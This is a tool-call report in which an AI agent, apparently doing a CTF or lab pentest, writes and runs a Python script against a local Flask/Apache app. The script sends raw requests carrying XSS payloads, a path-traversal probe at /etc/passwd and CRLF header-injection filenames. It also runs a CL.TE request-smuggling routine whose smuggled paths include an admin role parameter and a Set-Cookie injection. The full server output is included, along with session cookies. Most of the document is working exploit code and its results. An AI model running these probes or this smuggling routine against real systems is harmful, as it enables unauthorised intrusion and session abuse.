# Tool Call Report: bash

## Basic Info

- **Tool**: bash
- **Task**: 1-12
- **Identifier**: flask_error_header_reflect_pro
- **Call ID**: 3JFypVJsA321TU4GGOYUIw2M1zf

## Parameters

Parameter generation took **33.48s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "bash",
  "identifier": "flask_error_header_reflect_probe",
  "params": {
    "timeout": 30
  },
  "call_expectations": "~20s, check if any response header reflects user-controlled path fragments across error pages and static file Content-Disposition"
}
```

<|TOOL_PARAM_command_tplLr|>
cat > /tmp/flask_hdr_reflect.py << 'PYEOF'
import socket, re, time

TARGET = ("127.0.0.1", 32852)

def send_raw(req_bytes, timeout=5):
    s = socket.create_connection(TARGET, timeout=3)
    s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
    s.sendall(req_bytes)
    s.settimeout(timeout)
    data = b""
    try:
        while True:
            c = s.recv(8192)
            if not c: break
            data += c
    except: pass
    s.close()
    return data.decode("latin-1", errors="replace")

def login():
    body = b"username=test&password=test"
    req = b"POST /login HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: " + str(len(body)).encode() + b"\r\nConnection: close\r\n\r\n" + body
    resp = send_raw(req)
    m = re.search(r"Set-Cookie:\s*(session=[^;]+)", resp)
    return m.group(1) if m else None

def check_headers_reflect(resp, marker, label):
    hdr_end = resp.find("\r\n\r\n")
    hdr_section = resp[:hdr_end] if hdr_end > 0 else resp[:500]
    if marker in hdr_section:
        print(f"  [!!!] {label}: Marker '{marker}' FOUND in HEADERS!")
        for line in hdr_section.split("\r\n"):
            if marker in line:
                print(f"    {line}")
        return True
    return False

cookie = login()
print(f"Cookie: {cookie[:40]}..." if cookie else "NO COOKIE")

# Test 1: Special chars in path, check response headers
print("\n=== Test 1: Path special chars reflection in response headers ===")
test_paths = [
    "/REFLECT_MARK_12345",
    "/<script>alert(1)</script>",
    "/%3Cscript%3E",
    "/admin/../../etc/passwd",
    "/login;jsessionid=MARKER_ABC",
    "/?param=HEADER_MARK_XYZ",
]
for path in test_paths:
    req = f"GET {path} HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nCookie: {cookie}\r\nConnection: close\r\n\r\n".encode()
    resp = send_raw(req)
    marker = path.split("/")[-1].split("?")[0][:15]
    found = check_headers_reflect(resp, marker, f"GET {path[:30]}")
    if not found:
        # Also check full resp for marker
        if marker in resp and resp.find(marker) > resp.find("\r\n\r\n"):
            pass  # in body only, not header
        cl = re.search(r"Content-Length:\s*(\d+)", resp)
        st = resp.split("\r\n")[0] if resp else "EMPTY"
        print(f"  GET {path[:35]:35s} -> {st} CL={cl.group(1) if cl else '?'} (no header reflect)")

# Test 2: HEAD method
print("\n=== Test 2: HEAD method probes ===")
for path in ["/", "/dashboard", "/login", "/wifi_settings", "/admin_panel", "/static/css/bootstrap.min.css"]:
    req = f"HEAD {path} HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nCookie: {cookie}\r\nConnection: close\r\n\r\n".encode()
    resp = send_raw(req)
    marker = path.split("/")[-1] or "root"
    found = check_headers_reflect(resp, marker, f"HEAD {path}")
    hdr_end = resp.find("\r\n\r\n")
    headers = resp[:hdr_end] if hdr_end > 0 else resp
    cl = re.search(r"Content-Length:\s*(\d+)", headers)
    print(f"  HEAD {path:30s} -> {resp.split(chr(13))[0] if resp else 'EMPTY'} CL={cl.group(1) if cl else '?'}")
    # Print all headers for analysis
    for line in headers.split("\r\n")[1:6]:
        if line.strip():
            print(f"    {line}")

# Test 3: Content-Disposition path injection via /static/css/
print("\n=== Test 3: Content-Disposition filename reflection ===")
inject_names = [
    "TESTPROOF.css",
    "TEST%0d%0aX-Injected:1.css",
    "TEST\r\nX-Injected:1.css",
    "TEST\nX-Injected:1.css",
    "TEST%00.css",
]
for name in inject_names:
    req = f"GET /static/css/{name} HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nCookie: {cookie}\r\nConnection: close\r\n\r\n".encode()
    resp = send_raw(req)
    hdr_end = resp.find("\r\n\r\n")
    headers = resp[:hdr_end] if hdr_end > 0 else resp
    cd = re.search(r"Content-Disposition:.*", headers, re.IGNORECASE)
    st = resp.split("\r\n")[0] if resp else "EMPTY"
    cl = re.search(r"Content-Length:\s*(\d+)", headers)
    print(f"  /static/css/{name[:30]:30s} -> {st} CL={cl.group(1) if cl else '?'}")
    if cd:
        print(f"    {cd.group(0)}")
    # Check if injected content appears
    if "TESTPROOF" in headers:
        print(f"    [!!!] TESTPROOF reflected in headers!")
    if "X-Injected" in headers:
        print(f"    [!!!] X-Injected header found in response headers!")

# Test 4: Smuggling to trigger different status codes and compare headers
print("\n=== Test 4: Smuggling GET with various paths, compare full headers ===")
def smuggle_get(path, cookie_val):
    s = socket.create_connection(TARGET, timeout=5)
    s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
    smug = f"GET {path} HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nCookie: {cookie_val}\r\nConnection: close\r\n\r\n".encode()
    outer = b"0\r\n\r\n" + smug
    orq = b"POST / HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nTransfer-Encoding: chunked\r\nContent-Length: " + str(len(outer)).encode() + b"\r\nConnection: keep-alive\r\n\r\n" + outer
    s.sendall(orq)
    time.sleep(0.5)
    s.sendall(b"GET /login HTTP/1.1\r\nHost: 127.0.0.1:32852\r\n\r\n")
    s.settimeout(8)
    data = b""
    try:
        while True:
            c = s.recv(8192)
            if not c: break
            data += c
    except: pass
    s.close()
    return data.decode("latin-1", errors="replace")

smuggle_paths = [
    "/SMUGGLE_REFLECT_PROOF_ABC",
    "/<IMG SRC=x onerror=alert(1)>",
    "/admin_panel?role=admin",
    "/static/css/inject_test%0d%0aSet-Cookie:hacked=1.css",
    "/?redirect=data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==",
]
if cookie:
    for path in smuggle_paths:
        resp = smuggle_get(path, cookie)
        responses = re.split(r'(?=HTTP/1\.[01] \d+)', resp)
        print(f"\n  Smuggle GET {path[:40]}:")
        for i, r in enumerate(responses):
            if not r.startswith("HTTP"): continue
            hdr_end = r.find("\r\n\r\n")
            hdrs = r[:hdr_end]
            st = r.split("\r\n")[0]
            cl = re.search(r"Content-Length:\s*(\d+)", hdrs)
            marker = re.sub(r'[^a-zA-Z0-9_]', '', path.split("?")[0].split("/")[-1])[:15]
            reflected = marker in hdrs if marker else False
            print(f"    [{i}] {st} CL={cl.group(1) if cl else '?'} reflect={reflected}")
            if reflected:
                print(f"      [!!!] PATH REFLECTION IN HEADERS!")
                for line in hdrs.split("\r\n"):
                    if marker in line:
                        print(f"        {line}")
            # Show unique headers
            for line in hdrs.split("\r\n")[1:]:
                if any(k in line.upper() for k in ["X-", "CONTENT-DISP", "LOCATION", "SET-COOKIE", "VIA"]):
                    print(f"      {line}")

# Test 5: 404/405/500 header comparison
print("\n=== Test 5: Error response header field sets ===")
for path in ["/nonexistent_xyz", "/login", "/wifi_settings"]:
    req = f"GET {path} HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nCookie: {cookie or ''}\r\nConnection: close\r\n\r\n".encode()
    resp = send_raw(req)
    hdr_end = resp.find("\r\n\r\n")
    hdrs = resp[:hdr_end]
    print(f"\n  {path}:")
    for line in hdrs.split("\r\n"):
        print(f"    {line}")

print("\n=== DONE ===")
PYEOF
python3 /tmp/flask_hdr_reflect.py
<|TOOL_PARAM_command_END_tplLr|>
``````````

### Parsed Parameters (YAML)

``````````yaml
command: |-
    cat > /tmp/flask_hdr_reflect.py << 'PYEOF'
    import socket, re, time

    TARGET = ("127.0.0.1", 32852)

    def send_raw(req_bytes, timeout=5):
        s = socket.create_connection(TARGET, timeout=3)
        s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        s.sendall(req_bytes)
        s.settimeout(timeout)
        data = b""
        try:
            while True:
                c = s.recv(8192)
                if not c: break
                data += c
        except: pass
        s.close()
        return data.decode("latin-1", errors="replace")

    def login():
        body = b"username=test&password=test"
        req = b"POST /login HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: " + str(len(body)).encode() + b"\r\nConnection: close\r\n\r\n" + body
        resp = send_raw(req)
        m = re.search(r"Set-Cookie:\s*(session=[^;]+)", resp)
        return m.group(1) if m else None

    def check_headers_reflect(resp, marker, label):
        hdr_end = resp.find("\r\n\r\n")
        hdr_section = resp[:hdr_end] if hdr_end > 0 else resp[:500]
        if marker in hdr_section:
            print(f"  [!!!] {label}: Marker '{marker}' FOUND in HEADERS!")
            for line in hdr_section.split("\r\n"):
                if marker in line:
                    print(f"    {line}")
            return True
        return False

    cookie = login()
    print(f"Cookie: {cookie[:40]}..." if cookie else "NO COOKIE")

    # Test 1: Special chars in path, check response headers
    print("\n=== Test 1: Path special chars reflection in response headers ===")
    test_paths = [
        "/REFLECT_MARK_12345",
        "/<script>alert(1)</script>",
        "/%3Cscript%3E",
        "/admin/../../etc/passwd",
        "/login;jsessionid=MARKER_ABC",
        "/?param=HEADER_MARK_XYZ",
    ]
    for path in test_paths:
        req = f"GET {path} HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nCookie: {cookie}\r\nConnection: close\r\n\r\n".encode()
        resp = send_raw(req)
        marker = path.split("/")[-1].split("?")[0][:15]
        found = check_headers_reflect(resp, marker, f"GET {path[:30]}")
        if not found:
            # Also check full resp for marker
            if marker in resp and resp.find(marker) > resp.find("\r\n\r\n"):
                pass  # in body only, not header
            cl = re.search(r"Content-Length:\s*(\d+)", resp)
            st = resp.split("\r\n")[0] if resp else "EMPTY"
            print(f"  GET {path[:35]:35s} -> {st} CL={cl.group(1) if cl else '?'} (no header reflect)")

    # Test 2: HEAD method
    print("\n=== Test 2: HEAD method probes ===")
    for path in ["/", "/dashboard", "/login", "/wifi_settings", "/admin_panel", "/static/css/bootstrap.min.css"]:
        req = f"HEAD {path} HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nCookie: {cookie}\r\nConnection: close\r\n\r\n".encode()
        resp = send_raw(req)
        marker = path.split("/")[-1] or "root"
        found = check_headers_reflect(resp, marker, f"HEAD {path}")
        hdr_end = resp.find("\r\n\r\n")
        headers = resp[:hdr_end] if hdr_end > 0 else resp
        cl = re.search(r"Content-Length:\s*(\d+)", headers)
        print(f"  HEAD {path:30s} -> {resp.split(chr(13))[0] if resp else 'EMPTY'} CL={cl.group(1) if cl else '?'}")
        # Print all headers for analysis
        for line in headers.split("\r\n")[1:6]:
            if line.strip():
                print(f"    {line}")

    # Test 3: Content-Disposition path injection via /static/css/
    print("\n=== Test 3: Content-Disposition filename reflection ===")
    inject_names = [
        "TESTPROOF.css",
        "TEST%0d%0aX-Injected:1.css",
        "TEST\r\nX-Injected:1.css",
        "TEST\nX-Injected:1.css",
        "TEST%00.css",
    ]
    for name in inject_names:
        req = f"GET /static/css/{name} HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nCookie: {cookie}\r\nConnection: close\r\n\r\n".encode()
        resp = send_raw(req)
        hdr_end = resp.find("\r\n\r\n")
        headers = resp[:hdr_end] if hdr_end > 0 else resp
        cd = re.search(r"Content-Disposition:.*", headers, re.IGNORECASE)
        st = resp.split("\r\n")[0] if resp else "EMPTY"
        cl = re.search(r"Content-Length:\s*(\d+)", headers)
        print(f"  /static/css/{name[:30]:30s} -> {st} CL={cl.group(1) if cl else '?'}")
        if cd:
            print(f"    {cd.group(0)}")
        # Check if injected content appears
        if "TESTPROOF" in headers:
            print(f"    [!!!] TESTPROOF reflected in headers!")
        if "X-Injected" in headers:
            print(f"    [!!!] X-Injected header found in response headers!")

    # Test 4: Smuggling to trigger different status codes and compare headers
    print("\n=== Test 4: Smuggling GET with various paths, compare full headers ===")
    def smuggle_get(path, cookie_val):
        s = socket.create_connection(TARGET, timeout=5)
        s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        smug = f"GET {path} HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nCookie: {cookie_val}\r\nConnection: close\r\n\r\n".encode()
        outer = b"0\r\n\r\n" + smug
        orq = b"POST / HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nTransfer-Encoding: chunked\r\nContent-Length: " + str(len(outer)).encode() + b"\r\nConnection: keep-alive\r\n\r\n" + outer
        s.sendall(orq)
        time.sleep(0.5)
        s.sendall(b"GET /login HTTP/1.1\r\nHost: 127.0.0.1:32852\r\n\r\n")
        s.settimeout(8)
        data = b""
        try:
            while True:
                c = s.recv(8192)
                if not c: break
                data += c
        except: pass
        s.close()
        return data.decode("latin-1", errors="replace")

    smuggle_paths = [
        "/SMUGGLE_REFLECT_PROOF_ABC",
        "/<IMG SRC=x onerror=alert(1)>",
        "/admin_panel?role=admin",
        "/static/css/inject_test%0d%0aSet-Cookie:hacked=1.css",
        "/?redirect=data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==",
    ]
    if cookie:
        for path in smuggle_paths:
            resp = smuggle_get(path, cookie)
            responses = re.split(r'(?=HTTP/1\.[01] \d+)', resp)
            print(f"\n  Smuggle GET {path[:40]}:")
            for i, r in enumerate(responses):
                if not r.startswith("HTTP"): continue
                hdr_end = r.find("\r\n\r\n")
                hdrs = r[:hdr_end]
                st = r.split("\r\n")[0]
                cl = re.search(r"Content-Length:\s*(\d+)", hdrs)
                marker = re.sub(r'[^a-zA-Z0-9_]', '', path.split("?")[0].split("/")[-1])[:15]
                reflected = marker in hdrs if marker else False
                print(f"    [{i}] {st} CL={cl.group(1) if cl else '?'} reflect={reflected}")
                if reflected:
                    print(f"      [!!!] PATH REFLECTION IN HEADERS!")
                    for line in hdrs.split("\r\n"):
                        if marker in line:
                            print(f"        {line}")
                # Show unique headers
                for line in hdrs.split("\r\n")[1:]:
                    if any(k in line.upper() for k in ["X-", "CONTENT-DISP", "LOCATION", "SET-COOKIE", "VIA"]):
                        print(f"      {line}")

    # Test 5: 404/405/500 header comparison
    print("\n=== Test 5: Error response header field sets ===")
    for path in ["/nonexistent_xyz", "/login", "/wifi_settings"]:
        req = f"GET {path} HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nCookie: {cookie or ''}\r\nConnection: close\r\n\r\n".encode()
        resp = send_raw(req)
        hdr_end = resp.find("\r\n\r\n")
        hdrs = resp[:hdr_end]
        print(f"\n  {path}:")
        for line in hdrs.split("\r\n"):
            print(f"    {line}")

    print("\n=== DONE ===")
    PYEOF
    python3 /tmp/flask_hdr_reflect.py
shell: ""
timeout: 30
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] Auto-detected linux, using bash shell
[info] Executing bash login shell with 30 seconds timeout
[info] Bash binary: bash
[info] Script file: /home/djx/yakit-projects/temp/ai_bash_script_1715045587.sh
[info] Stdout(stream):
Cookie: session=mto_isk7rowIvhxguQKmCxdMx2GzYxsl...

=== Test 1: Path special chars reflection in response headers ===
  GET /REFLECT_MARK_12345                 -> HTTP/1.1 404 NOT FOUND CL=207 (no header reflect)
  GET /<script>alert(1)</script>          -> HTTP/1.1 404 NOT FOUND CL=207 (no header reflect)
  GET /%3Cscript%3E                       -> HTTP/1.1 404 NOT FOUND CL=207 (no header reflect)
  GET /admin/../../etc/passwd             -> HTTP/1.1 400 Bad Request CL=341 (no header reflect)
  GET /login;jsessionid=MARKER_ABC        -> HTTP/1.1 404 NOT FOUND CL=207 (no header reflect)
  [!!!] GET /?param=HEADER_MARK_XYZ: Marker '' FOUND in HEADERS!
    HTTP/1.1 302 FOUND
    Date: Fri, 04 Dec 2026 03:48:59 GMT
    Server: Apache/2.4.67 (Debian)
    Content-Length: 199
    Location: /login
    Cache-Control: public, max-age=0
    Pragma: no-cache
    Expires: 0
    Vary: Cookie
    Set-Cookie: session=mto_isk7rowIvhxguQKmCxdMx2GzYxsl5r3PlYdhIr4; Expires=Wed, 14 Oct 2026 03:48:59 GMT; HttpOnly; Path=/
    Connection: close
    Content-Type: text/html; charset=utf-8

=== Test 2: HEAD method probes ===
  HEAD /                              -> HTTP/1.1 302 FOUND CL=199
    Date: Fri, 04 Dec 2026 03:48:59 GMT
    Server: Apache/2.4.67 (Debian)
    Content-Length: 199
    Location: /login
    Cache-Control: public, max-age=0
  HEAD /dashboard                     -> HTTP/1.1 200 OK CL=4115
    Date: Fri, 04 Dec 2026 03:48:59 GMT
    Server: Apache/2.4.67 (Debian)
    Content-Length: 4115
    Cache-Control: public, max-age=0
    Pragma: no-cache
  HEAD /login                         -> HTTP/1.1 500 INTERNAL SERVER ERROR CL=265
    Date: Fri, 04 Dec 2026 03:48:59 GMT
    Server: Apache/2.4.67 (Debian)
    Content-Length: 265
    Cache-Control: public, max-age=0
    Pragma: no-cache
  HEAD /wifi_settings                 -> HTTP/1.1 500 INTERNAL SERVER ERROR CL=265
    Date: Fri, 04 Dec 2026 03:48:59 GMT
    Server: Apache/2.4.67 (Debian)
    Content-Length: 265
    Cache-Control: public, max-age=0
    Pragma: no-cache
  HEAD /admin_panel                   -> HTTP/1.1 200 OK CL=5293
    Date: Fri, 04 Dec 2026 03:48:59 GMT
    Server: Apache/2.4.67 (Debian)
    Content-Length: 5293
    Cache-Control: public, max-age=0
    Pragma: no-cache
  [!!!] HEAD /static/css/bootstrap.min.css: Marker 'bootstrap.min.css' FOUND in HEADERS!
    Content-Disposition: inline; filename=bootstrap.min.css
  HEAD /static/css/bootstrap.min.css  -> HTTP/1.1 200 OK CL=220780
    Date: Fri, 04 Dec 2026 03:48:59 GMT
    Server: Apache/2.4.67 (Debian)
    Content-Length: 220780
    Last-Modified: Fri, 10 Apr 2026 03:35:50 GMT
    Content-Disposition: inline; filename=bootstrap.min.css

=== Test 3: Content-Disposition filename reflection ===
  /static/css/TESTPROOF.css                  -> HTTP/1.1 404 NOT FOUND CL=207
  /static/css/TEST%0d%0aX-Injected:1.css     -> HTTP/1.1 404 NOT FOUND CL=207
  /static/css/TEST
X-Injected:1.css         -> HTTP/1.1 400 Bad Request CL=293
  /static/css/TEST
X-Injected:1.css          -> HTTP/1.1 400 Bad Request CL=293
  /static/css/TEST%00.css                    -> HTTP/1.1 404 Not Found CL=311

=== Test 4: Smuggling GET with various paths, compare full headers ===

  Smuggle GET /SMUGGLE_REFLECT_PROOF_ABC:
    [1] HTTP/1.1 405 METHOD NOT ALLOWED CL=153 reflect=False
      Cache-Control: public, max-age=0
    [2] HTTP/1.1 404 NOT FOUND CL=207 reflect=False
      Cache-Control: public, max-age=0
      Set-Cookie: session=mto_isk7rowIvhxguQKmCxdMx2GzYxsl5r3PlYdhIr4; Expires=Wed, 14 Oct 2026 03:48:59 GMT; HttpOnly; Path=/

  Smuggle GET /<IMG SRC=x onerror=alert(1)>:
    [1] HTTP/1.1 405 METHOD NOT ALLOWED CL=153 reflect=False
      Cache-Control: public, max-age=0
    [2] HTTP/1.1 400 Bad Request CL=321 reflect=False

  Smuggle GET /admin_panel?role=admin:
    [1] HTTP/1.1 405 METHOD NOT ALLOWED CL=153 reflect=False
      Cache-Control: public, max-age=0
    [2] HTTP/1.1 200 OK CL=5293 reflect=False
      Cache-Control: public, max-age=0
      Set-Cookie: session=mto_isk7rowIvhxguQKmCxdMx2GzYxsl5r3PlYdhIr4; Expires=Wed, 14 Oct 2026 03:49:01 GMT; HttpOnly; Path=/

  Smuggle GET /static/css/inject_test%0d%0aSet-Cookie::
    [1] HTTP/1.1 405 METHOD NOT ALLOWED CL=153 reflect=False
      Cache-Control: public, max-age=0
    [2] HTTP/1.1 404 NOT FOUND CL=207 reflect=False
      Cache-Control: public, max-age=0
      Set-Cookie: session=mto_isk7rowIvhxguQKmCxdMx2GzYxsl5r3PlYdhIr4; Expires=Wed, 14 Oct 2026 03:49:01 GMT; HttpOnly; Path=/

  Smuggle GET /?redirect=data:text/html;base64,PHNjcml:
    [1] HTTP/1.1 405 METHOD NOT ALLOWED CL=153 reflect=False
      Cache-Control: public, max-age=0
    [2] HTTP/1.1 302 FOUND CL=199 reflect=False
      Location: /login
      Cache-Control: public, max-age=0
      Set-Cookie: session=mto_isk7rowIvhxguQKmCxdMx2GzYxsl5r3PlYdhIr4; Expires=Wed, 14 Oct 2026 03:49:02 GMT; HttpOnly; Path=/

=== Test 5: Error response header field sets ===

  /nonexistent_xyz:
    HTTP/1.1 404 NOT FOUND
    Date: Fri, 04 Dec 2026 03:49:02 GMT
    Server: Apache/2.4.67 (Debian)
    Content-Length: 207
    Cache-Control: public, max-age=0
    Pragma: no-cache
    Expires: 0
    Vary: Cookie
    Set-Cookie: session=mto_isk7rowIvhxguQKmCxdMx2GzYxsl5r3PlYdhIr4; Expires=Wed, 14 Oct 2026 03:49:02 GMT; HttpOnly; Path=/
    Connection: close
    Content-Type: text/html; charset=utf-8

  /login:
    HTTP/1.1 200 OK
    Date: Fri, 04 Dec 2026 03:49:02 GMT
    Server: Apache/2.4.67 (Debian)
    Content-Length: 3090
    Cache-Control: public, max-age=0
    Pragma: no-cache
    Expires: 0
    Vary: Cookie,Accept-Encoding
    Set-Cookie: session=mto_isk7rowIvhxguQKmCxdMx2GzYxsl5r3PlYdhIr4; Expires=Wed, 14 Oct 2026 03:49:02 GMT; HttpOnly; Path=/
    Connection: close
    Content-Type: text/html; charset=utf-8

  /wifi_settings:
    HTTP/1.1 200 OK
    Date: Fri, 04 Dec 2026 03:49:02 GMT
    Server: Apache/2.4.67 (Debian)
    Content-Length: 5040
    Cache-Control: public, max-age=0
    Pragma: no-cache
    Expires: 0
    Vary: Cookie,Accept-Encoding
    Set-Cookie: session=mto_isk7rowIvhxguQKmCxdMx2GzYxsl5r3PlYdhIr4; Expires=Wed, 14 Oct 2026 03:49:02 GMT; HttpOnly; Path=/
    Connection: close
    Content-Type: text/html; charset=utf-8

=== DONE ===

[info] Execution completed in 3s
``````````

## STDERR

(empty)
